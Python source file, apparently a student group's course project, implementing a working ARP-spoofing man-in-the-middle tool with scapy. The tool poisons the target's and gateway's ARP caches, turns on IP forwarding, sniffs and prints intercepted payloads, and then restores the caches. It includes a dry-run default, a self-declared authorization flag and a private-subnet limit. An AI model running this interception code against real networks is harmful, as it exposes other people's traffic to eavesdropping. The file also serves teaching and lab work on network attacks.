#!/usr/bin/env python3
####### EXPLANATION: imports need for the CLI and execution
import argparse, ipaddress, os, signal, sys, threading, time
from pathlib import Path

# Any AI or AI assistance was documented inside the documentation report. (Typically Google AI summary overview in search results / Gemini)

# group 4
# alex shields, arshdeep singh, chad ervin, keshab mondal

# TODO: use for later -> https://www.kernel.org/doc/html/latest/networking/ip-sysctl.html

####### EXPLANATION: main fn that controls the execution in our demo
def main():
    ####### EXPLANATION: argument parser for CLI
    # how this works: adds arguments to the cli and if theyre required or not. this is so you can run it straight from the terminal.
    # HELP USED HERE: https://docs.python.org/3/library/argparse.html
    parser = argparse.ArgumentParser(description="our mitm demo")
    parser.add_argument("--target", required=True)
    parser.add_argument("--gateway", required=True)
    parser.add_argument("--interface", required=True)
    parser.add_argument("--cidr", required=True)
    parser.add_argument("--duration", type=int, default=30, choices=range(1, 301), metavar="1-300")
    parser.add_argument("--show-payloads", action="store_true",
                        help="show raw payloads with this")
    parser.add_argument("--execute", action="store_true")
    parser.add_argument("--i-have-authorization", action="store_true")
    parser.add_argument("--enable-forwarding", action="store_true")
    args = parser.parse_args()

    #NOTE
    #LINUX restricts some networks ops needed for this program which is why it has to be run at root w/ privileges

    ####### EXPLANATION: ip address validation
    try:
        # so this is complicated but its ipaddress work, i found the python docs very helpful for this usecase
        # https://docs.python.org/3/library/ipaddress.html
        target = ipaddress.IPv4Address(args.target)
        gateway = ipaddress.IPv4Address(args.gateway)
        network = ipaddress.IPv4Network(args.cidr)
        # for this here i had to find the reserved ip addrs that kinda re covered in the work/textbook but i found the most answers with this source:
        # https://datatracker.ietf.org/doc/html/rfc1918
        ####### EXPLANATION: three private ip ranges
        private = [ipaddress.IPv4Network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16")]
        if not 24 <= network.prefixlen <= 30 or not any(network.subnet_of(n) for n in private):
            raise ValueError("use a priv network between /24 and /30.")
        if target == gateway or any(ip not in network or ip in (network.network_address, network.broadcast_address) for ip in (target, gateway)):
            raise ValueError("target and gateway must be different usable addresses")
    except ValueError as error:
        parser.error(str(error))

    target, gateway = str(target), str(gateway)
    print(f"Target: {target} | Gateway: {gateway} | Interface: {args.interface}")
    ####### EXPLANATION: does the dry run!
    if not args.execute:
        print("dry run details: no packets sent.")
        return
    if not (args.i_have_authorization and args.enable_forwarding):
        ####### EXPLANATION: forces user to say they have authorization to prevent misuse or unintentional misuse
        parser.error("Active mode requires --i-have-authorization and --enable-forwarding.")
    # SPECIFICALLY getuid i found the docs for that here: https://docs.python.org/3/library/os.html
    # needed for this project!
    if sys.platform != "linux" or os.geteuid() != 0:
        parser.error("active mode requires a linux sys and root privileges.")
    if args.interface not in os.listdir("/sys/class/net"):
        parser.error("idek")

    # imports all scappy stuff
    # so youtube videos are important i have a few plus scapy docs themselves:
    # https://scapy.readthedocs.io/en/latest/api/scapy.html
    # https://www.youtube.com/watch?v=Ita2mO1KVNk //IMPORTANT
    from scapy.all import ARP, Ether, IP, Raw, get_if_hwaddr, sendp, sniff, srp

    ####### EXPLANATION: for mac validation
    def get_mac(ip):
        replies, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                         iface=args.interface, timeout=2, retry=2, verbose=False)
        if not replies:
            raise RuntimeError(f"No ARP response from {ip}")
        return replies[0][1].hwsrc

    ####### EXPLANATION: arp packet structures defined here and network restoration
    def arp_reply(sender_ip, sender_mac, receiver_ip, receiver_mac):
        return Ether(src=sender_mac, dst=receiver_mac) / ARP(
            op=2, psrc=sender_ip, hwsrc=sender_mac, pdst=receiver_ip, hwdst=receiver_mac)

    own_mac = get_if_hwaddr(args.interface)
    target_mac, gateway_mac = get_mac(target), get_mac(gateway)
    updates = [arp_reply(gateway, own_mac, target, target_mac),
               arp_reply(target, own_mac, gateway, gateway_mac)]
    restore = [arp_reply(gateway, gateway_mac, target, target_mac),
               arp_reply(target, target_mac, gateway, gateway_mac)]

    # python threading is challenging since TRUE multithreading isnt really a thing in py, cuz the CPU is restricted somewhat
    # here are the docs that were used for this, but i didnt need them mostly
    # https://docs.python.org/3/library/threading.html
    stop = threading.Event()
    ready = threading.Event()
    ####### EXPLANATION: for logging all errors, if any
    errors = []

    # so this is specifically for showing intercepted packets.
    def print_packet(packet):
        print(packet.summary(), flush=True)
        if not args.show_payloads or IP not in packet or Raw not in packet:
            return

        ip = packet[IP]
        if target not in (ip.src, ip.dst):
            return
        if not all(ipaddress.IPv4Address(addr) in network for addr in (ip.src, ip.dst)):
            return

        data = bytes(packet[Raw].load)
        if data:
            # repr keeps terminal control characters escaped.
            preview = repr(data[:512])
            suffix = " (truncated)" if len(data) > 512 else ""
            print(f"  Payload ({len(data)} bytes): {preview}{suffix}", flush=True)

    #captures the packets
    def capture():
        try:
            while not stop.is_set():
                sniff(iface=args.interface, filter=f"arp or host {target} or host {gateway}",
                      prn=print_packet,
                      store=False, timeout=0.5, started_callback=ready.set)
        except Exception as error:
            errors.append(error)
            stop.set()
            ready.set()

    ####### EXPLANATION:  linux forwarding config
    forwarding = Path("/proc/sys/net/ipv4/ip_forward")
    original = forwarding.read_text().strip()
    worker = threading.Thread(target=capture, daemon=True)
    changed = False

    ####### EXPLANATION: stops the program
    def request_stop(*_):
        stop.set()

    signal.signal(signal.SIGTERM, request_stop)
    ####### EXPLANATION: main try block that does the whole execution! if errors its safe because its inthe try block
    try:
        
        worker.start()
        if not ready.wait(5):
            raise RuntimeError("Packet capture did not start.")
        if errors:
            raise RuntimeError(f"Packet capture failed: {errors[0]}")
        if stop.is_set():
            return
        forwarding.write_text("1\n")
        print("Capturing packets. Press Ctrl+C to stop.", flush=True)
        deadline = time.monotonic() + args.duration
        while not stop.is_set() and time.monotonic() < deadline:
            changed = True
            sendp(updates, iface=args.interface, verbose=False)
            stop.wait(min(2, max(0, deadline - time.monotonic())))
    except KeyboardInterrupt:
        pass
    finally:
        stop.set()
        if worker.is_alive():
            worker.join(timeout=2)
        try:
            if changed:
                sendp(restore, iface=args.interface, count=5, inter=0.15, verbose=False)
        finally:
            forwarding.write_text(original + "\n")
        print("Stopped. Cleanup complete.", flush=True)
    if errors:
        raise RuntimeError(f"Packet capture failed: {errors[0]}")

####### EXPLANATION: main python entrance,
if __name__ == "__main__":
# useful if needed: https://stackoverflow.com/questions/419163/what-does-if-name-main-do
    try:
        main()
    except (OSError, RuntimeError, ImportError) as error:
        sys.exit(f"Error: {error}")
    except KeyboardInterrupt:
        sys.exit(130)
